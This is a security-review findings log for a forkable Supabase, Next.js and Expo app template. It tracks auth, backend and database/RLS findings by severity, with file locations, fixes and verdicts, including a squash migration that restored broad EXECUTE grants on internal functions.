# Security Findings

Last reviewed: 2026-05-22 (Domain 1: Auth & Session) | Reviewer: security-reviewer (opus) | Branch: dev (5f0d339f) | Baseline: main
Last updated: 2026-05-22 (Domain 1 review: 0 P0, 0 P1, 1 P2 new, 4 P3 new; 1 pre-existing finding now Fixed)

## Iter-9 Domain 1 results (Auth & Session, 2026-05-22)

Scope: apps/web/lib/supabase/proxy.ts, apps/web/lib/auth/**, apps/web/app/(auth)/**, apps/web/app/(app)/**/layout.tsx (auth checks), apps/web/lib/supabase/{server,anon,service}.ts, apps/web/lib/admin/server-actions.ts, supabase/config.toml [auth] section, supabase/migrations/20260519195650_squashed_baseline.sql (auth triggers), apps/mobile/src/app/(auth)/**, apps/mobile/src/app/_layout.tsx, apps/mobile/src/lib/auth-context.tsx, apps/mobile/src/lib/auth/oauth.ts, packages/db/src/{client.native,client.web,errors}.ts, packages/hooks/src/{use-realtime-channel,use-realtime-profile,use-profile}.ts.

| ID | Severity | Domain | File:Line | Description | Status | Fixed In |
|----|----------|--------|-----------|-------------|--------|----------|
| auth:server-actions.ts:consent_version_unbounded | P2 should-fix | Server Actions | apps/web/lib/auth/server-actions.ts:75-77 | `recordConsent(documentType, documentVersion)` validates `documentVersion` only via `z.string().min(1).max(50)`. Any signed-in user can call this from DevTools with an arbitrary version string (e.g. `recordConsent("terms_of_service", "v999-evil")`) and pollute `user_consents`. Not privilege escalation, but it taints the legal-defensibility audit trail that consent tracking exists to produce: when a fork is sued over T&C breach, the `document_version` column is the proof of what version the user agreed to, and a poisoned row makes that proof unreliable. Fix: ignore client-supplied `documentVersion` and read the active version server-side from `CONSENT_CONFIG.termsVersion`/`privacyVersion` (env-backed), or validate the input matches the current active version exactly. | Open | |
| auth:callback-route.ts:oauth_admin_redirect_inconsistency | P3 nit | OAuth | apps/web/app/(auth)/callback/route.ts:18-21 | After `exchangeCodeForSession(code)` succeeds, the route redirects to `next` (validated) or `/portal/dashboard`. It never calls `resolveRedirectByRole()`. Web password login (login-form.tsx:62-64) routes admins to `/admin` when no explicit return URL. So an admin signing in via OAuth lands at `/portal/dashboard`, not `/admin`. Cosmetic UX inconsistency, not a vulnerability. Worth aligning for product symmetry. | Open | |
| auth:callback-route.ts:code_param_unvalidated | P3 hardening | OAuth | apps/web/app/(auth)/callback/route.ts:9-18 | `code` query param is passed directly to `supabase.auth.exchangeCodeForSession(code)` with only a null-check. No length cap, no charset validation. The SDK validates internally, so this is not a current exploit, but defense-in-depth would cap length (e.g. 256 chars) and reject non-URL-safe characters before the SDK call. Same applies to `/confirm` route.ts:10 `token_hash` (only existence check). | Open | |
| auth:config-toml:prod_email_sent_rate_limit_unhinted | P3 hardening | Auth Config | supabase/config.toml:207, 471-493 | `[auth.rate_limit] email_sent = 2` per hour is correct for the bundled Supabase SMTP (template comment warns forks to raise it). However the commented `[remotes.production]` override block (lines 471-493) does NOT include a `[remotes.production.auth.rate_limit]` example. A fork who uncomments the prod block as instructed will still inherit `email_sent = 2` and lock real users out on the 3rd email of a session (signup confirm + magic-link retry + password reset). Add a commented `[remotes.production.auth.rate_limit] email_sent = 60` (or similar) inside the production override block with a comment explaining the rationale. Sister of `config:supabase:auth_session_24h` (iter-7) which did this for `[auth.sessions]`. | Open | |
| auth:auth-context.tsx:module_load_supabase_client | P3 nit | Mobile auth | apps/mobile/src/lib/auth-context.tsx:21 | `const supabase = createClient();` runs at module load time. The env validation (`apps/mobile/src/lib/env.ts`) is side-effect imported in `_layout.tsx:20`, but module resolution order is not strictly guaranteed across React Native bundlers and OTA updates. If load order ever shifts so `auth-context.tsx` evaluates before `env.ts`, the user sees a generic "Missing EXPO_PUBLIC_SUPABASE_URL" thrown from packages/db instead of the friendlier Zod error from env.ts. Same pattern in `apps/mobile/src/lib/auth/oauth.ts:28`, `apps/mobile/src/app/(auth)/login.tsx:24`, `apps/mobile/src/app/(auth)/update-password.tsx:25`, `apps/mobile/src/app/(auth)/forgot-password.tsx:23`. Fix: move all five to lazy-construct inside the handler/component (`apps/mobile/src/app/(auth)/sign-up.tsx:51` already does this correctly with the comment "Construct client lazily inside the handler"). | Open | |

## Status updates from prior findings

| ID | Prior status | New status | Notes |
|----|--------------|-----------|-------|
| mobile:auth-gate:segments_tuple_oauth_callback_skip_broken | Pre-existing (open) | Fixed | apps/mobile/src/app/_layout.tsx:63 now uses `segments[segments.length - 1] === "callback"` and the segments type was widened to `readonly string[]` (line 53). The OAuth callback skip-guard is no longer a no-op. Verified by reading current file. |

## Iter-8 results (depth re-audit, ADR-0092 in scope)

Iter-7 baseline (8 closed findings) all remain resolved. No re-flags of decided items. New findings below are NOT regressions; they surfaced from depth-first sweeps of high-blast-radius surfaces that iter-7 covered breadth-first.

| ID | Severity | Domain | File:Line | Description | Status | Fixed In |
|----|----------|--------|-----------|-------------|--------|----------|
| realtime:app-settings-listener:missing_private_true | Should-fix | Realtime | apps/web/components/realtime/app-settings-listener.tsx:29 | Listener subscribes to `app-settings-updates` without `{ config: { private: true } }`. Server broadcasts (after May 15 hardening, migration `20260515225949_realtime_admin_topics_acl.sql`) use `private=true` gated by RLS on `realtime.messages` (admin-scoped). Result: `router.refresh()` never fires for admins across tabs; sidebar/navbar/title silently stop reflecting app_name edits. Non-admins still see updates via `revalidateTag` on next navigation (no change in their experience). | Fixed | 26bee2e |
| privacy:use-profile:pii_to_browser_console | Nit | Privacy | packages/hooks/src/use-profile.ts:94 | `console.error("...", { data })` dumps full profile (email, names, org) when RPC shape is malformed. Will leak to session-replay tools (LogRocket/FullStory/Sentry Replay) when wired. Logs only `Object.keys(data ?? {})` now. | Fixed | cfe8a83 |
| rls:storage_objects:avatars_policies_missing_to_authenticated | P3 hardening | RLS | supabase/migrations/20260510214510_admin_update_user_profile_and_avatar_storage_rls.sql:153-195 | 3 avatar policies default to PUBLIC instead of `TO authenticated` like all sibling `files_*` policies. Not exploitable today (predicates fail closed for anon); copy-paste drift risk for forks adding new buckets. Re-issued with `TO authenticated` in migration `20260518154122_security_iter8_p3_hardening.sql`. | Fixed | 5f3fc42 |
| rpc:log_audit_event:no_internal_role_gate | P3 hardening | Function security | supabase/migrations/20260505135208_squashed_baseline.sql:1721-1734 (+ log_email, log_integration_event) | 3 of 5 log RPCs lacked the internal `current_setting('role') NOT IN (...)` defense-in-depth gate that `log_event` carries. If a future GRANT-EXECUTE-to-authenticated slips in (the `protect_profile_fields` regression class), audit-log poisoning becomes possible. Role gate ported to `log_audit_event`, `log_email`, `log_integration_event` in migration `20260518154122_security_iter8_p3_hardening.sql`. Negative test: each RPC raises 42501 under `SET ROLE authenticated`. `log_analytics_event` intentionally deferred (same class, lower stakes). | Fixed | 5f3fc42 |
| rls:user_files:select_admin_visibility_gap | P3 hardening | RLS | supabase/migrations/20260505135208_squashed_baseline.sql:user_files policies | No admin SELECT policy. Not vulnerable today (no admin UI). Flagged proactively so the next phase (admin file management) ships RLS + UI in the SAME migration, avoiding the silent-zero-rows trap. | Deferred (no UI yet) |
| config:storage:avatars_omission_undocumented | Nit | Documentation | supabase/functions/_shared/storage-constants.ts:15 | `ALLOWED_UPLOAD_BUCKETS` deliberately omits `avatars` (handled by `packages/storage/src/avatar.ts` direct path). Without a header comment, a fork copying the EF pattern will create an inconsistent ACL surface. Header comment added documenting the contract. | Fixed | 5f3fc42 |
| reportError:throwing_reporter_bubbles | Nit | Observability | packages/db/src/errors.ts:23-25 | Default `_reporter` is console (cannot throw). Once a fork wires PostHog/Sentry, init-failures throw into the call site and convert the auth-error message into a meta-error. Wrapped `_reporter` call in try/catch (observability best-effort). | Fixed | 755d34c |
| mobile:errorReporter:swap_point_unwired | Nit | Mobile observability | apps/mobile/src/app/_layout.tsx | iter-7 shipped `setErrorReporter(fn)` swap point with CHANGELOG promise "once mobile wires its reporter". Wiring never happened. Wired `setErrorReporter(reportError)` at module level so `@pareto/db` errors reach the mobile observability shim. | Fixed | 369337e |

## Pre-existing discovered (NOT introduced by iter-8)

| ID | File:Line | Description | Status |
|----|-----------|-------------|--------|
| mobile:auth-gate:segments_tuple_oauth_callback_skip_broken | apps/mobile/src/app/_layout.tsx:57 (was line 48 pre-iter-8) | `isCallback = segments[1] === "callback"` against `segments: [string]` (length 1 tuple). `segments[1]` is always `undefined`, so `isCallback` is always `false`. The "Skip redirect during OAuth callback to avoid racing with code exchange" guard is a no-op: OAuth callback races with redirect. TS error TS2493 visible on `pnpm turbo typecheck @pareto/mobile`. Existed pre-iter-8 on `ca8ff54`. Fix needs deliberate change (likely `segments.length > 1 && segments[1] === "callback"`) and OAuth flow re-test. Not blocking iter-8 release; flag for next mobile session. | Pre-existing (open) |

## Iter-8 reports (in trees/security-iter-8/reports/)

- `reports/security-iter-8.md` security-reviewer: P0=0, P1=0, P2=0, P3=4, Nit=1
- `reports/edge-cases-iter-8.md` edge-cases-reviewer: critical=0, should-fix=1, nit=3, pre-existing=1
- `reports/db-iter-8.md` db-reviewer: 0 critical, 0 should-fix, 3 nit (no new migrations beyond iter-7)

## Iter-7 follow-up (preserved for history)

Scope: 108 security-sensitive files changed dev vs main (auth, storage refactor, edge functions, RLS migrations, mobile auth). Pre-merge release audit for forkable template; defaults here propagate to every fork.

| ID | Severity | Domain | File:Line | Description | Status | Fixed In |
|----|----------|--------|-----------|-------------|--------|----------|
| rls:legal_pages:missing_force_rls | P2 | RLS | supabase/migrations:legal_pages | `legal_pages` is the only mutable user-data table without `FORCE ROW LEVEL SECURITY`. Re-analysis: applying FORCE naively would break the admin Legal editor because `upsert_legal_page` is SECURITY DEFINER with no INSERT/UPDATE policies. Per `rls-pragmatic.md`, FORCE is not needed when only `authenticated`/`anon` query and the SECURITY DEFINER writer carries its own authorization. | Deferred (ADR-0092) | c1291a5 |
| rls:user_activity:missing_force_rls | P2 | RLS | supabase/migrations:user_activity | Same class as the row above. Only writer is `touch_user_activity()` SECURITY DEFINER (rate-limited HOT update). Only reader is `is_admin()`-gated SELECT. No SECURITY DEFINER reader to compromise. ADR-0092 documents the intentional asymmetry with `push_tokens` and lists fork-time triggers to revisit. | Deferred (ADR-0092) | c1291a5 |
| rls:user_activity:no_insert_update_policies | P3 | RLS | supabase/migrations:user_activity | Zero INSERT/UPDATE/DELETE policies (correct-by-omission today). ADR-0092 documents that forks adding non-admin writers MUST add explicit policies (the trigger criterion is enumerated in the ADR). | Deferred (ADR-0092) | c1291a5 |
| config:supabase:auth_session_24h | P3 | Auth Config | supabase/config.toml:299 | `[auth.sessions] timebox = "24h", inactivity_timeout = "8h"`. Added commented `[remotes.production.auth.sessions]` block in the production-override section with three profile recommendations (fintech 8h/30m, internal 12h/1h, consumer baseline). One-line tightening path for forks. | Fixed | dd5bf0d |
| config:supabase:no_captcha | P3 | Auth Config | supabase/config.toml:225 | Added inline trigger criteria above the commented `[auth.captcha]` block: enable when >10k MAU, processing payments/PII, or observing credential stuffing in logs. Forks now know WHEN to enable instead of guessing. | Fixed | dd5bf0d |
| storage:avatars:public_bucket_intentional | P3 | Storage | supabase/migrations/20260511044515_avatars_bucket_public.sql | Public bucket flip documented as intentional. Cannot edit the applied migration; fork warning + revert steps consolidated into ADR-0092 (the iter-7 follow-up ADR that already covers fork-readiness for this release). | Documented (ADR-0092) | c1291a5 |
| mobile:avatar:bypasses_edge_function | P3 | Mobile Storage | apps/mobile/src/lib/storage/avatar.native.ts:110 | Refactor to route through `storage-create-upload-url` Edge Function. FormData/Blob serialization on RN is the historical blocker; revisit when mobile uploads other entity types where the per-user EF rate limit and DB row creation become load-bearing. Tracked as DEBT-014 in `docs/product/app-snapshot.md`. Storage RLS still bounds attack surface to own-folder. | Deferred (DEBT-014) | — |
| mobile:client.native:console_error_logs | P3 | Mobile | packages/db/src/client.native.ts:20,27,34 | Replaced 3 `console.error` calls with `reportError` from `@pareto/db/errors`. Added `setErrorReporter(fn)` so apps can swap the default console impl at startup (e.g. mobile wires `apps/mobile/src/lib/observability/reportError`). Default unchanged when no override is set. | Fixed | e608e44 |

## Database Security Advisors (local)

Ran via Docker `psql` (Supabase MCP advisors not available in this thread). Filter: security-only.

| Check | Result |
|---|---|
| Tables without RLS in `public` | 0 (clean) |
| `SECURITY DEFINER` functions without `SET search_path` | 0 (clean, including 5 broadcast triggers using `search_path=''`) |
| Tables with RLS enabled but missing FORCE | 2 (`legal_pages`, `user_activity`) - intentional per ADR-0092 |
| `EXECUTE` on profile RPCs to `anon` | Revoked in `20260508003322_revoke_anon_from_profile_rpcs.sql` |
| `get_push_tokens_for_users` accessible to authenticated/anon | Hardened in `20260518004403_harden_get_push_tokens_for_users.sql` |
| `protect_profile_fields` binary GUC bypass | Narrowed to per-column allowlist in `20260516195038_narrow_protect_profile_fields_bypass.sql` |
| Realtime broadcast topics without `private=true` | 0 (all 5 admin/profile topics use `private=true` + matching SELECT policy on `realtime.messages`) |
| Realtime `realtime.messages` SELECT policies | 2 ("Admin realtime topics", "Profile topic owner only") - both correctly scope by `realtime.topic()` AND identity predicate |

## Checklist Results

See prior version of this file (last reviewed 2026-05-17 pre-followup) for the full 30-row checklist. All entries remain PASS or N/A after the iter-7 follow-up commits (no new code paths introduced; only docs, an ADR, a config comment, and a DRY refactor of the existing `reportError` helper).

## Positive Observations

Unchanged from prior version. Summary: iter-5 + iter-6 hardening shipped clean, Realtime broadcast hardening is exemplary, Edge Functions follow a consistent security envelope, storage refactor preserves all security guarantees, mobile auth context handles the getSession race correctly, CSRF at the right layer, defense-in-depth on `upsert_legal_page`, error mapper allowlist (`USER_FACING_MESSAGES`), `auth-listener-sync-only` is followed everywhere, production override block in config.toml has good fork ergonomics (now extended with `[remotes.production.auth.sessions]` example).

## Verdict

**Iter-7:** Approve (closed 8 findings).

**Iter-8:** Approve with Suggestions. ADR-0092 holds (FORCE asymmetry, public avatars bucket, DEBT-014 mobile avatar EF bypass all confirmed). One functional bug (EC-1 broadcast listener) worth a 1-line fix before next squash to main; 5 P3/Nit hardening items are template-quality polish, not release blockers.

Final tally (after this PR):
- P0=0, P1=0 (no release blockers)
- Should-fix=0 open (EC-1 Fixed in 26bee2e)
- P3 hardening=0 open (avatar `TO authenticated`, log RPC role gates, ALLOWED_UPLOAD_BUCKETS comment: all closed in followup batch 8b, commit `5f3fc42`)
- P3=1 deferred (user_files admin SELECT, ships when admin UI lands)
- Nit=0 open (3 of 3 Fixed: privacy + reportError isolation + mobile reporter wiring)

Pre-existing: 1 discovered bug in mobile OAuth callback skip-guard (segments tuple). Documented in table above; needs separate session.

No findings re-flag closed iter-7 items. ADR-0092 stands.

---

## Iter-9 results: Domain 3 Backend / Edge Functions / Webhooks / Server Actions (2026-05-22)

Scoped backend-only audit on `dev` (clean tree, post-iter-8). Reviewer: security-reviewer (opus). Covered surfaces:

- 5 deployed Edge Functions (`send-email`, `send-push`, `storage-create-upload-url`, `storage-confirm-file`, `storage-delete-file`) + 1 example (`_examples/business-logic`)
- 9 shared modules in `supabase/functions/_shared/`
- 2 Route Handlers (`/api/ai/chat`, `/api/auth/logout`)
- 7 Server Action files in `apps/web/lib/{auth,admin,actions}/`
- Backend layer rules in `apps/web/lib/{supabase,security,email,logging,auth}/`

Final tally: **P0=0, P1=0, P2=1 new (deferred), P3=2 new, Nit=2 new**. No regressions, no re-flagged iter-7/8 items. Approve. Posture remains "release-grade" for the template.

| ID | Severity | Domain | File:Line | Description | Status | Fixed In |
|----|----------|--------|-----------|-------------|--------|----------|
| config:env:allowed_origins_undocumented | P2 | Config / Edge Function CORS | `supabase/functions/_shared/cors.ts:13` + `apps/web/.env.example` | The CORS module FAILS to start (throws) in production when `ALLOWED_ORIGINS` env var is empty (correct), but the variable is documented NOWHERE: not in `apps/web/.env.example`, not in `supabase/config.toml`, not in `supabase/.env.example`, not in `README.md`. A fork deploying Edge Functions to a non-local Supabase project will hit a 500 on first request with no breadcrumb pointing at the missing env var. The fork-discovery cost is wasted hours per fork. This is the most likely fork failure mode on this iteration. | Open | — |
| backend-layer:ai-chat:webhook-class-route-handler | P3 | Backend layer | `apps/web/app/api/ai/chat/route.ts:1-181` | The `/api/ai/chat` Route Handler is correctly classified per ADR-0062 (AI streaming via Vercel AI SDK). However, mobile invokes this route via `Authorization: Bearer` (comment on line 6), which couples mobile to Vercel rollbacks (the exact anti-pattern `backend-layer-selection.md` warns about for webhooks). Risk is bounded: AI chat is not money-critical and a rollback only degrades chat, not billing. Documented here so forks that turn this into a billing-adjacent endpoint (e.g., AI-assistant for paid tier) re-evaluate the layer choice. | Open (documentation gap) | — |
| auth:ai-chat:bearer-token-passed-positional | P3 | Auth | `apps/web/app/api/ai/chat/route.ts:82-84` | `supabase.auth.getUser(bearerToken)` is called with a positional token. Supabase-js's `getUser(jwt?)` accepts a JWT and validates it server-side, which is correct. But the path mixes two auth contexts in the same client: the cookie-bound `createClient()` from `@/lib/supabase/server` (cookies) is reused with a positional Bearer token (header). On a session-cookie path the cookie-client identity is used; on a Bearer path the JWT is validated against Supabase Auth but the SAME client instance still has the cookie session attached. If a future change adds `supabase.from()` after `getUser`, RLS will run as the COOKIE user, not the Bearer user. Today the route does no Supabase queries after auth (only invokes OpenRouter), so this is latent. Mitigation: create a dedicated Bearer-only client when `Authorization` is present (mirroring the EF pattern `createAuthClient(authHeader)`), or document the constraint above the call. | Open | — |
| dx:cors-fail:no-fork-fingerprint | Nit | DX / Operability | `supabase/functions/_shared/cors.ts:13-15` | The `throw new Error("ALLOWED_ORIGINS must be set in production")` runs at module load. Deno EF cold-start logs will show the throw but without a "how to fix" pointer (env var name spelled, expected format, doc URL). Forks hitting this fail-closed branch in dev without `ENV=production` set get a silent missing-CORS-header instead. Add `console.error("[cors] ALLOWED_ORIGINS empty — set as comma-separated origins, e.g. https://app.example.com,https://mobile.example.com")` next to the throw, OR drop the production-only gate and require ALLOWED_ORIGINS unconditionally. | Open | — |
| dx:resend-default-from:example-domain | Nit | DX / Production safety | `supabase/functions/_shared/email.ts:39` and `apps/web/lib/email/index.ts:42` | Both Resend adapters fall back to `"App <noreply@example.com>"` / `"Pareto <noreply@example.com>"` when `RESEND_FROM_EMAIL` is missing. With a valid `RESEND_API_KEY` but missing `RESEND_FROM_EMAIL`, Resend will REJECT (`example.com` is not a verified domain) and the user-facing error is the sanitized `EMAIL_001 "Email could not be sent."` — the actual cause (unset env var) lives only in EF logs. Forks will burn time on this. Either fail-fast at module load when `RESEND_API_KEY` is set but `RESEND_FROM_EMAIL` is missing, or replace the silent default with an explicit "MUST_SET_RESEND_FROM_EMAIL" sentinel that Resend rejects with a recognizable error. | Open | — |

### Re-audit of iter-7/8 baseline (Backend scope only)

All P0/P1/P2/P3 items closed in iter-7/8 within the Backend scope remain RESOLVED:

| Prior item | Verification | Status |
|---|---|---|
| RPC error-mapper allowlist (ADR-0090, USER_FACING_MESSAGES) | `packages/db/src/errors.ts:79-83` allowlist present; `handleError` enforces sanitized messages, with ZodError special-cased; raw PostgrestError messages cannot leak to UI | Resolved |
| `log_event` typo class (db-review Wave 2) | `_shared/system-log.ts:43` direct INSERT bypasses RPC schema-cache failure surface; typed factory in `_shared/supabase-client.ts:19-35` turns RPC name typos into compile errors | Resolved |
| Service-role key never bundled to client | `apps/web/lib/env.ts:5` keeps `SUPABASE_SERVICE_ROLE_KEY` in `server` block; `apps/web/lib/supabase/service.ts:1` enforces `"server-only"`; no grep matches for service-role under any `NEXT_PUBLIC_*` or `EXPO_PUBLIC_*` var | Resolved |
| Edge Function shared CORS module | All 5 deployed functions import from `_shared/cors.ts`; no per-function CORS literals | Resolved |
| Edge Function rate limiting | All 4 user-facing functions (send-email, storage-create/confirm/delete) use `_shared/rate-limit.ts` with operation-scoped keys; send-push is service-role-only (no IP RL needed) | Resolved |
| Webhook signature verification | No webhooks present (no Stripe / Resend inbound / Twilio / RevenueCat / GitHub handlers in this template iteration) | N/A — re-confirmed scope |
| Server Action chain (auth -> Zod -> authorize) | All 7 Server Actions confirmed: `withAction` enforces auth via `requireAuthAction` / `requireActiveUserAction` / `requireAdminAction`; each action runs `safeParse` before invocation; admin server-actions add `assertCanModifyUser` privilege-escalation guard | Resolved |
| Service-role bearer constant-time comparison | `send-push/index.ts:82-98` uses `crypto.subtle.timingSafeEqual` with XOR fallback | Resolved |
| Body-size caps + UTF-8 byte measurement | `send-email` 64KB, `send-push` 256KB, `/api/ai/chat` 64KB; all measured via `TextEncoder().encode(raw).byteLength` (not `string.length`) | Resolved |
| Information disclosure (404 = "garbage UUID" + "valid UUID not owned by me") | `storage-confirm-file:114-119` and `storage-delete-file:114-120` use the same response for both, defeating enumeration probes | Resolved |
| Same-origin POST gate on `/api/auth/logout` | Origin and Referer both checked; intentional fail-open on both-null is justified per OWASP; idempotent op so trade-off is acceptable | Resolved |

### Backend layer violations

**None found.** The template currently has:

- 5 Edge Functions (cross-platform business logic; correct per ADR-0062)
- 1 Route Handler for AI streaming (`/api/ai/chat`: justified by Vercel AI SDK streaming; AI is not in mobile scope today)
- 1 Route Handler for same-origin logout (`/api/auth/logout`: web-only, justified)
- 7 Server Action files all in `apps/web/lib/{auth,admin,actions}/`, all using `withAction` chain (auth -> Zod -> RPC). All current Server Actions pass the 2-year test (admin-only UI for now). Forks that take any of these to mobile will need a migration to Edge Functions, per the standing rule.

**No webhooks present** in the template. The standard `~/.claude/agent-os/standards/global/backend-layer-selection.md` rule against webhooks in `apps/web/app/api/` is moot today. When forks add Stripe / Resend inbound / RevenueCat webhooks, those MUST go to `supabase/functions/`.

### Edge Functions inventory (5 deployed + 1 example)

| Function | Auth | CORS | Rate limit | Notes |
|---|---|---|---|---|
| `send-email` | Bearer JWT via `createAuthClient` + `getUser()` | `_shared/cors.ts` (origin whitelist) | 30 req / 60s per IP, pre-auth (fails closed on missing IP header) | Discriminated Zod schema per template; NFC + lowercase email comparison defends against unicode-normalization bypass; XSS-safe HTML helpers from `_shared/email-html.ts` |
| `send-push` | Service-role bearer (constant-time compare) | NO CORS preflight (intentional: S2S only) | None (bounded by `MAX_USER_IDS=1000` + service-key gate) | Returns `notification_ids`/`recipient_count`/`sent_count`; per-chunk timeout 10s via AbortController; stale-token cleanup scoped by `(user_id, token)` pair |
| `storage-create-upload-url` | Bearer JWT via `createAuthClient` + `getUser()` | `_shared/cors.ts` | 20 req / 60s per user, op-scoped key `storage:create:{userId}` | DB row created FIRST then signed URL; orphan-row left for janitor on signed-URL failure |
| `storage-confirm-file` | Bearer JWT via `createAuthClient` + `getUser()` | `_shared/cors.ts` | 20 req / 60s per user, op-scoped key `storage:confirm:{userId}` | Idempotent re-confirm; 40001 mapped to 409; UUID-format = 404 (enumeration-resistant) |
| `storage-delete-file` | Bearer JWT via `createAuthClient` + `getUser()` | `_shared/cors.ts` | 20 req / 60s per user, op-scoped key `storage:delete:{userId}` | DB soft-delete FIRST then storage cleanup; orphan-storage logged as critical for janitor retry |
| `_examples/business-logic` | Bearer JWT example | None | None | Reference scaffold, NOT deployed |

### Checklist results (key)

| Check | Status |
|---|---|
| Webhook signature verification | N/A (no webhooks in template) |
| Edge Function key scope (anon vs service) | PASS (`createAuthClient` = anon + auth header; `createServiceClient` = service role; correct per function) |
| Wildcard CORS in production | PASS (origin whitelist in shared module; throws on empty in `ENV=production`) |
| Server Action chain (auth + Zod + authorize) | PASS (all 7 actions verified) |
| Route Handlers as Supabase proxies without server-side auth | PASS (both route handlers self-authenticate, proxy.ts correctly excludes `/api/*` from cookie-only redirect) |
| Service-role key in client bundles | PASS (`env.ts` keeps it server-only; `lib/supabase/service.ts` has `"server-only"`) |
| Edge Function shared `_shared/cors.ts` | PASS (5/5 functions use it) |
| Rate limiting present on user-facing EFs | PASS (4/4 user-facing EFs have IP or per-user limits) |
| Input validation on EF bodies | PASS (Zod on send-email; manual + UUID regex on send-push; manual on storage-*) |
| Raw error messages forwarded to client | PASS (all EFs map known error codes; unmapped -> generic "unexpected"; `withAction` maps to stable ActionError codes; `handleError` enforces `USER_FACING_MESSAGES` allowlist) |
| Response-first pattern for webhooks | N/A (no webhooks) |
| SQL injection in EFs | PASS (no string-concatenated SQL; all DB access via typed RPC) |
| Idempotency on EF handlers | PASS where applicable (`storage-confirm-file` idempotent on same `(entity_type, entity_id)`) |
| Server Actions bypassing RLS via service role | EXAMINED: `admin/server-actions.ts` uses service client deliberately for `auth.admin.*` SDK + admin-on-admin guard (`assertCanModifyUser`); `upsert-legal-page.ts` uses service client because RPC is REVOKEd from authenticated; both justified with comments |
| CORS per-function vs shared | PASS (shared module used in all functions) |
| Correlation IDs | NOT IMPLEMENTED (P3 nice-to-have; not flagged because template ships without a tracing backbone) |
| Internal error detail leakage | PASS (error mapper allowlist `USER_FACING_MESSAGES` is the defense; iter-7/8 closed multiple paths into it) |
| Timeout handling on long-running EFs | PASS (`send-push` AbortController 10s per Expo chunk) |
| Inconsistent response envelope | PASS (all EFs use `_shared/envelope.ts`; Server Actions use `actionOk`/`actionFail`) |
| Dead/unused EFs deployed | NONE (only `_examples/` example is not deployed; correctly outside any deployed path) |

### Positive observations (Backend)

- The two-adapters policy (ADR-0080) is followed: Node `lib/email/index.ts` and Deno `_shared/email.ts` keep parallel semantics. Same with the two rate-limit modules.
- `withAction` is the right abstraction for Server Actions: auth + Zod + revalidatePath + error mapping in one wrapper means new actions converge on the same chain by default.
- Privilege-escalation guards in admin actions (`assertCanModifyUser`) check the RESOLVED user against the SDK key (id vs email) instead of trusting the caller's input. This blocks the "non-admin userId + admin email" bypass that would otherwise let an attacker mint a recovery link for an admin.
- The `USER_FACING_MESSAGES` allowlist in `packages/db/src/errors.ts` is exemplary: even if a future hook forgets to wrap errors, raw Postgrest text cannot reach the UI.
- Constant-time bearer comparison in `send-push` defends against timing attacks on the service-role key.
- Operation-scoped rate-limit keys (`storage:create:`, `storage:delete:`, `storage:confirm:`) prevent a create flood from starving deletes for the same user.
- `_shared/system-log.ts` direct INSERT bypasses the PostgREST schema-cache failure mode (correct decision after the `log_error -> log_event` typo class).
- `validateRedirectUrl` defends against open-redirect via host check + backslash + CR/LF + URL parser. The same util is referenced by ADR-0041 / ADR-0043 (return-url canonical). Re-confirmed clean.
- The fail-open branch on `/api/auth/logout` for "both Origin and Referer null" is explicitly justified in the comment with a clear threat-model trade-off. Production-grade reasoning.

### Verdict

**Approve with Suggestions.** Backend posture is strong: 0 P0, 0 P1. The one P2 (ALLOWED_ORIGINS undocumented) is a fork-time failure trap that propagates to every downstream fork; flag a doc fix before the next squash to main. The two P3 documentation items (AI chat backend-layer note + ai-chat bearer/cookie client mix) are template polish, not release blockers. The two Nits (cors throw message + Resend default FROM) are DX improvements that pay back as soon as the first fork hits them.

No findings re-flag closed iter-7/8 items. No new rules or standards are needed; all gaps are documentation / fork ergonomics issues, not security primitive gaps.

---

## Iter-9 results: Domain 2 Database / RLS / SECURITY DEFINER (2026-05-22)

Scoped database-only audit on `dev` (clean tree, post-iter-8 squash). Reviewer: security-reviewer (opus). Scope:

- 1 squashed baseline migration (`supabase/migrations/20260519195650_squashed_baseline.sql`, 4897 lines) -- 50 SECURITY DEFINER functions, 14 public tables, 27 RLS policies, 16 triggers, 12 storage policies
- `supabase/seed.sql` (429 lines, 3 fixture users + 10K bulk-generated profiles)
- `packages/db/src/errors.ts` (USER_FACING_MESSAGES allowlist, error mapper)
- Live psql probes against `supabase_db_pareto` (10h uptime, populated from baseline + seed)

Final tally: **P0=2 new (CRITICAL REGRESSIONS introduced by squash), P1=0, P2=0, P3=2 new, Nit=0**. The two P0s are squash artifacts: the iter-7/iter-8 hardening (audit-log RPC grants + realtime.messages SELECT policies) was NOT preserved by the `pg_dump`-based squash. The defense-in-depth runtime gates (`assert_internal_role`, `private=true` on send) still hold, BUT the design intent of "two layers" is broken to one layer. This propagates to every fork.

| ID | Severity | Domain | File:Line | Description | Status | Fixed In |
|----|----------|--------|-----------|-------------|--------|----------|
| rpc:log_functions:grants_regressed_to_anon_authenticated | P0 (regression) | Function security / RLS | `supabase/migrations/20260519195650_squashed_baseline.sql:4151-4628` (8 functions, lines 4207, 4227, 4340, 4476, 4483, 4490, 4497, 4504) | Eight internal-only SECURITY DEFINER functions are granted EXECUTE to `anon` and `authenticated` after the squash. Affected: `log_audit_event`, `log_email`, `log_event`, `log_integration_event`, `log_analytics_event`, `bulk_insert_notifications`, `create_notification`, `get_push_tokens_for_users`. Verified live via `pg_proc.proacl`: `{postgres=X,anon=X,authenticated=X,service_role=X}`. Standard `supabase/audit-log-rpc.md` explicitly says: "Always REVOKE ALL FROM PUBLIC, anon, authenticated (not just REVOKE FROM authenticated). Named roles inherit PUBLIC grants; the shorter form silently leaves the vector open." The iter-7/iter-8 migrations (`20260508003322_revoke_anon_from_profile_rpcs.sql`, `20260518004403_harden_get_push_tokens_for_users.sql`, `20260518154122_security_iter8_p3_hardening.sql`) explicitly hardened these; the squash regenerated them with pg_dump's default GRANT-to-all-roles output and discarded the intentional REVOKEs. Defense-in-depth (inline `current_setting('role')` allowlist OR `assert_internal_role()` call) HOLDS at runtime, blocking actual exploitation with 42501. Impact today: attacker calling `log_audit_event` directly hits the inline gate and gets `service_role required`. BUT: the broken first layer (REVOKE) means a future regression in any of the 5 inline gates immediately becomes audit-log poisoning, notification spam, or push-token enumeration. For a forkable template, this two-layer guarantee is non-negotiable: forks that add a 6th `log_*` RPC and forget the inline gate are immediately exploitable. Equally important: the squash WILL emit the same pattern next time, so a one-shot REVOKE migration is insufficient: need either (a) a post-squash hardening migration in `supabase/migrations/` that runs LAST (timestamp after the squash) OR (b) a pg_dump --no-acl wrapper that omits the default grants. | Open | -- |
